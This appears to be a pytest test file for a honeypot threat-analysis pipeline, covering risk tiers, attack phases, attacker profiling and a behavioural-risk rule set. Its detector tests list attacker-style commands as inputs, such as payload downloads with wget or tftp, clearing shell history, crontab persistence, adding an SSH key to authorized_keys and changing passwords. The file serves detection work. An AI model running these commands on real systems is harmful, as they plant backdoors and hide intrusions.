"""Phase 11: each feature rule on its own, with exact boundaries (D-095 to D-100, D-109).
Standard library only; runs in .venv."""
import math

import pytest

from ai_core.observations import behavior as B
from ai_core.observations import features as F
from ai_core.observations.features import (AttackerProfile as AP, BehavioralRisk as BR, EngagementDepth as ED,
                                           ModelConfidence as MC, SessionPhase as SP, ThreatTier as TT)
from ai_core.sessions.fullsession import build_full_session, clean_full_session

US = 1_000_000


def scores(**kw):
    s = {l: 0.0 for l in F.LABELS}
    s.update({k.replace("_", " "): v for k, v in kw.items()})
    return s


# ---- labels ---------------------------------------------------------------------------------------

def test_labels_equal_the_classifier_contract():
    from ai_core.classifier import LABELS
    assert F.LABELS == LABELS
    assert len(F.LABELS) == 7 and set(F.THREAT_WEIGHTS) == set(F.LABELS)


# ---- threat tier (D-095) --------------------------------------------------------------------------

@pytest.mark.parametrize("risk,tier", [
    (0.0, TT.LOW), (0.3 - 1e-12, TT.LOW), (0.3, TT.MEDIUM), (0.5, TT.MEDIUM),
    (0.7 - 1e-12, TT.MEDIUM), (0.7, TT.HIGH), (1.0, TT.HIGH)])
def test_threat_bins_exact_boundaries(risk, tier):
    assert F.threat_tier_from_risk(risk) is tier


@pytest.mark.parametrize("bad", [-0.01, 1.01, math.nan, math.inf, True, None, "0.5"])
def test_threat_rejects_invalid_risk(bad):
    with pytest.raises(ValueError):
        F.threat_tier_from_risk(bad)


def test_threat_weights_are_the_approved_values():
    assert dict(F.THREAT_WEIGHTS) == {"Impact": 1.0, "Persistence": 1.0, "Defense Evasion": 1.0, "Execution": 0.8,
                                      "Discovery": 0.5, "Other": 0.4, "Harmless": 0.0}
    assert F.THREAT_RULE_VERSION == "cdp-threat-v1"


def test_harmless_probability_never_raises_threat():
    assert F.risk_from_model_scores(scores(Harmless=1.0)) == 0.0
    assert F.threat_tier_from_risk(F.risk_from_model_scores(scores(Harmless=0.99, Discovery=0.1))) is TT.LOW


@pytest.mark.parametrize("kw,risk,tier", [
    ({"Discovery": 0.99}, 0.495, TT.MEDIUM),           # recon-only never reaches HIGH
    ({"Discovery": 0.59}, 0.295, TT.LOW),
    ({"Execution": 0.875}, 0.8 * 0.875, None),          # boundary computed in floating point
    ({"Execution": 0.9}, 0.72, TT.HIGH),
    ({"Impact": 0.7}, 0.7, TT.HIGH),
    ({"Persistence": 0.69}, 0.69, TT.MEDIUM),
    ({"Defense Evasion": 0.45, "Discovery": 0.95}, 0.475, TT.MEDIUM),
    ({"Other": 0.75}, 0.30000000000000004, TT.MEDIUM),
    ({"Other": 0.74}, 0.296, TT.LOW),
])
def test_threat_risk_is_max_weighted_probability(kw, risk, tier):
    r = F.risk_from_model_scores(scores(**{k.replace(" ", "_"): v for k, v in kw.items()}))
    assert r == pytest.approx(risk, abs=1e-15)
    if tier is not None:
        assert F.threat_tier_from_risk(r) is tier


def test_threat_uses_sub_threshold_probabilities_too():
    # Persistence 0.45 is not a predicted label but is still threat evidence (R is not a decision).
    assert F.threat_tier_from_risk(F.risk_from_model_scores(scores(Persistence=0.45))) is TT.MEDIUM


def test_threat_from_rule_labels_uses_presence_only():
    assert F.risk_from_rule_labels(["Discovery"]) == 0.5
    assert F.risk_from_rule_labels(["Discovery", "Execution"]) == 0.8
    assert F.risk_from_rule_labels(["Persistence"]) == 1.0
    for bad in ([], ["Harmless"], ["Nope"]):
        with pytest.raises(ValueError):
            F.risk_from_rule_labels(bad)


@pytest.mark.parametrize("bad", [{}, scores(Discovery=1.5), scores(Discovery=math.nan), {"Discovery": 0.5},
                                 {**scores(), "Discovery": True}])
def test_risk_from_model_scores_rejects_invalid(bad):
    with pytest.raises(ValueError):
        F.risk_from_model_scores(bad)


# ---- session phase (D-096) ------------------------------------------------------------------------

@pytest.mark.parametrize("label,phase", [("Discovery", SP.RECON), ("Execution", SP.EXPLOIT), ("Impact", SP.EXPLOIT),
                                         ("Persistence", SP.PERSIST), ("Defense Evasion", SP.PERSIST),
                                         ("Other", None), ("Harmless", None)])
def test_phase_mapping_for_all_seven_labels(label, phase):
    assert F.phase_from_labels([label]) is phase


@pytest.mark.parametrize("labels,phase", [
    (["Discovery", "Execution"], SP.EXPLOIT), (["Discovery", "Persistence"], SP.PERSIST),
    (["Execution", "Defense Evasion"], SP.PERSIST), (["Impact", "Discovery", "Harmless"], SP.EXPLOIT),
    (["Harmless", "Other"], None), ([], None),
    (["Persistence", "Discovery", "Execution", "Impact", "Defense Evasion", "Other", "Harmless"], SP.PERSIST)])
def test_multilabel_phase_takes_the_most_advanced(labels, phase):
    assert F.phase_from_labels(labels) is phase
    assert F.phase_from_labels(list(reversed(labels))) is phase       # order-independent


# ---- model confidence (D-097) ---------------------------------------------------------------------

def test_confidence_uses_lowest_predicted_probability():
    assert F.confidence_from_model(scores(Discovery=0.7), ["Discovery"]) == (MC.HIGH, 0.7)
    assert F.confidence_from_model(scores(Discovery=0.6999999), ["Discovery"])[0] is MC.LOW
    assert F.confidence_from_model(scores(Discovery=0.99, Execution=0.71), ["Discovery", "Execution"]) == (MC.HIGH, 0.71)
    # a confident Harmless cannot hide a marginal attack label
    assert F.confidence_from_model(scores(Harmless=0.95, Execution=0.55), ["Execution", "Harmless"]) == (MC.LOW, 0.55)
    assert F.confidence_from_model(scores(), []) == (MC.LOW, None)
    assert F.CONFIDENCE_THRESHOLD == 0.7


# ---- timestamps -----------------------------------------------------------------------------------

def test_parse_utc_us():
    assert F.parse_utc_us("1970-01-01T00:00:01.000001Z") == 1_000_001
    assert F.parse_utc_us("2026-11-04T03:00:28.435913Z") == F.parse_utc_us("2026-11-04T05:00:28.435913+02:00")
    for bad in (None, "", "yesterday", "2026-11-04T03:00:28", 12345, "2026-13-01T00:00:00Z"):
        assert F.parse_utc_us(bad) is None          # missing, unparseable or naive


def test_session_duration():
    assert F.session_duration_us("2026-01-01T00:00:00.000000Z", "2026-01-01T00:01:00.000000Z") == 60 * US
    assert F.session_duration_us("2026-01-01T00:00:00.000000Z", "2026-01-01T00:00:00.000000Z") == 0
    assert F.session_duration_us("2026-01-01T00:00:01.000000Z", "2026-01-01T00:00:00.000000Z") == -US
    assert F.session_duration_us(None, "2026-01-01T00:00:00.000000Z") is None
    assert F.session_duration_us("2026-01-01T00:00:00.000000Z", "garbage") is None


# ---- attacker profile (D-098) ---------------------------------------------------------------------

@pytest.mark.parametrize("count,duration_us,profile", [
    (10, 60 * US, AP.HUMAN),            # exactly 10/minute is HUMAN
    (11, 60 * US, AP.AUTOMATED),
    (10, 60 * US - 1, AP.AUTOMATED),    # just above 10/minute
    (1, 6 * US, AP.HUMAN),              # 10/minute
    (1, 6 * US - 1, AP.AUTOMATED),
    (5, 300 * US, AP.HUMAN),
    (7, 38_470_000, AP.AUTOMATED),      # captured lab session 307491d7cd54 (~10.9/minute)
])
def test_profile_rate_boundary_is_exact(count, duration_us, profile):
    got, rate, reason = F.attacker_profile(count, duration_us)
    assert got is profile and reason is None
    assert rate == pytest.approx(count * 60 * US / duration_us)


@pytest.mark.parametrize("count,duration_us", [(5, None), (5, 0), (5, -1), (0, 60 * US), (0, None)])
def test_profile_undefined_rate_is_human_with_reason(count, duration_us):
    assert F.attacker_profile(count, duration_us) == (AP.HUMAN, None, "profile_rate_undefined")


# ---- engagement depth (D-099) ---------------------------------------------------------------------

@pytest.mark.parametrize("count,duration_us,depth", [
    (5, 60 * US, ED.DEEP), (5, 60 * US - 1, ED.SHALLOW), (4, 600 * US, ED.SHALLOW), (100, 60 * US, ED.DEEP),
    (0, 0, ED.SHALLOW), (5, -1, ED.SHALLOW)])
def test_depth_boundaries(count, duration_us, depth):
    assert F.engagement_depth(count, duration_us) == (depth, None)


def test_depth_unknown_duration_is_shallow():
    assert F.engagement_depth(50, None) == (ED.SHALLOW, "depth_duration_unknown")


# ---- behavioural risk (D-100 as amended by D-109) -------------------------------------------------

def risk(text):
    return B.assess_behavior(text)


def ids(text):
    return [m.indicator_id for m in risk(text).matches]


@pytest.mark.parametrize("command,indicator", [
    ("wget http://example.invalid/a.sh", "B-DL-001"), ("curl -O http://example.invalid/a", "B-DL-001"),
    ("tftp -g -r a.sh example.invalid", "B-DL-001"), ("busybox ftpget example.invalid a a", "B-DL-001"),
    ("scp a b:", "B-DL-001"), ("/usr/bin/wget x", "B-DL-001"),
    ("chmod +x a.sh", "B-EX-001"), ("chmod 777 /tmp/x", "B-EX-001"),
    ("rm -rf /tmp/*", "B-RM-001"), ("/bin/rm -f x", "B-RM-001"),
    ("history -c", "B-HI-001"), ("unset HISTFILE", "B-HI-001"), ("export HISTFILE=/dev/null", "B-HI-001"),
    ("echo x | crontab -", "B-PE-001"), ("crontab -r", "B-PE-001"), ("crontab /tmp/c", "B-PE-001"),
    ("(crontab -l ; echo x) | crontab -", "B-PE-001"), ("crontab", "B-PE-001"),
    ("echo ssh-rsa AAAA >> ~/.ssh/authorized_keys", "B-PE-002"), ("cat /root/.ssh/authorized_keys", "B-PE-002"),
    ("cd ~ && cat .ssh/authorized_keys", "B-PE-002"),
    ("passwd", "B-PW-001"), ('echo "root:x" | chpasswd', "B-PW-001"),
])
def test_each_indicator_matches_its_attempt(command, indicator):
    text = build_full_session([command])          # the real Phase 7 section0-v1 text
    a = risk(text)
    assert a.risk is BR.RISKY and indicator in ids(text)
    assert a.to_dict()["attempted"] is True       # recorded as an attempt, never a confirmed modification


@pytest.mark.parametrize("command", [
    "crontab -l", "cat /etc/passwd", "uname -a", "ls -la /tmp", "history", "echo HISTFILE", "WGET x",
    "wgetx", "xwget", "mywget", "chmodx", "rmdir x", "cat x.ssh/authorizedkeys", "cat /.ssh/authorizedkeysx",
    "passwdx", "cat /etc/passwd-", "python -c print"])
def test_token_matching_has_no_substring_hits(command):
    assert risk(build_full_session([command])).risk is BR.SAFE


def test_empty_and_none_are_safe():
    for text in ("", None):
        a = risk(text)
        assert a.risk is BR.SAFE and a.matches == ()


def test_non_str_is_rejected():
    with pytest.raises(TypeError):
        B.assess_behavior(42)


def test_evidence_is_the_rules_own_pattern_not_raw_input():
    a = risk(build_full_session(["wget http://198.51.100.7/secret-name.sh", "echo x | crontab -"]))
    dumped = repr(a.to_dict())
    assert "198.51.100" not in dumped and "secret-name" not in dumped
    assert [(m.indicator_id, m.pattern) for m in a.matches] == [("B-DL-001", "wget"),
                                                               ("B-PE-001", "crontab (not followed by -l)")]


def test_ruleset_is_well_formed_and_token_based():
    assert B.BEHAVIOR_RULESET == "cdp-behavior-v1"
    assert len({i.indicator_id for i in B.INDICATORS}) == len(B.INDICATORS) == 7
    for ind in B.INDICATORS:
        for p in ind.patterns:
            assert p.kind in ("token", "path", "sequence", "unless_next")      # no substring kind (D-109)
            for tok in p.tokens:
                assert clean_full_session(tok) == [tok], f"{tok!r} is not in section0-v1 form"


def test_captured_lab_sessions_are_safe(conn, cowrie_fixture_path):
    from ai_core.normalizer.follower import LogFollower
    LogFollower(conn, cowrie_fixture_path).replay()
    rows = [dict(r) for r in conn.execute("SELECT session_id, full_session FROM sessions")]
    assert len(rows) == 14
    assert all(risk(r["full_session"]).risk is BR.SAFE for r in rows)    # recon, crontab -l, python -c only
